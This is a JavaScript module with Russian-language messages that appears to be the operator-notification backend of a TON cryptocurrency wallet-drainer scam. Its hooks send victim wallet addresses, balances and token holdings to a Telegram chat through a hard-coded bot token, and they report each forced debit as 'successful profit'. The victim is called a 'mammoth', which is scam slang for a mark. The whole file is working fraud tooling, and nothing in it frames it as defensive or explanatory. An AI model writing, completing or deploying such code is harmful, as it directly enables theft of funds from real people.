// ВПИШИ СВОИ ЗНАЧЕНИЯ ТУТ
const BOT_TOKEN = "9136335540:AAEN-2dE4xNA8iCrm_y_JnXu_mEC6LiRz44"; 
const CHAT_ID = ""; // Например "-1001234567890"

async function send(text, opts = {}) {
    if (!BOT_TOKEN || !CHAT_ID) return;
    const body = { chat_id: CHAT_ID, text, parse_mode: "HTML", disable_web_page_preview: true, ...opts };
    try {
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(body),
        });
    } catch (e) {}
}

function short(addr) {
    return addr ? addr.slice(0, 6) + "..." + addr.slice(-4) : "—";
}

export async function onConnect({ address, username, userId }) {
    const user = username && username !== "unknown" ? ` @${username}` : (userId !== "unknown" ? ` id ${userId}` : "");
    await send(`<b>Мамонт подключил кошелек</b>${user}\nКошелёк: <code>${short(address)}</code>\n<a href="https://tonviewer.com/${address}">tonviewer</a>`);
}

export async function onBalance({ address, balanceTon, nfts = 0, jettons = 0, jettonDetails = "" }) {
    let text = `<b>Баланс:</b> ${balanceTon} TON\n<b>NFT:</b> ${nfts}\n<b>Jetton:</b> ${jettons}\n`;
    if (jettonDetails) text += `\n<b>Токены:</b>\n<code>${jettonDetails}</code>\n`;
    text += `<i>${short(address)}</i>`;
    await send(text);
}

export async function onSignStart({ address, amountTon, messagesCount = 1 }) {
    await send(`<b>Переход на списание</b> ${short(address)}\nСумма: <b>${amountTon} TON</b>\nСообщений: ${messagesCount}`);
}

export async function onSigned({ address, amountTon, txHash, messagesCount = 1 }) {
    await send(`<b>Успешный профит!</b>\nКошелёк: <code>${short(address)}</code>\nСумма: <b>${amountTon} TON</b>\n` + (txHash ? `<a href="https://tonviewer.com/transaction/${txHash}">tonviewer</a>` : ""));
}

export async function onRejected({ address, reason }) {
    if (!reason) return;
    const ignore = ["User rejects the action", "User declined the transaction", "Canceled by user", "Отменено пользователем", "WebAppMethodUnsupported", "TON_CONNECT_SDK_ERROR"];
    if (ignore.some((txt) => reason.includes(txt))) return;

    const isInsufficient = reason.includes("insufficient") || reason.includes("not enough") || reason.includes("balance is too low") || reason.includes("Transaction was not sent") || reason.includes("not_enough_funds");
    if (isInsufficient) {
        await send(`<b>Отмена транзы</b> ${short(address)}\nПричина: Недостаточно TON`);
        return;
    }
    await send(`<b>Ошибка</b> ${short(address)}\nПричина: ${reason}`);
}

export async function onError({ where, message }) {
    await send(`<b>Ошибка на бэкенде</b> (${where})\n<code>${message}</code>`);
}
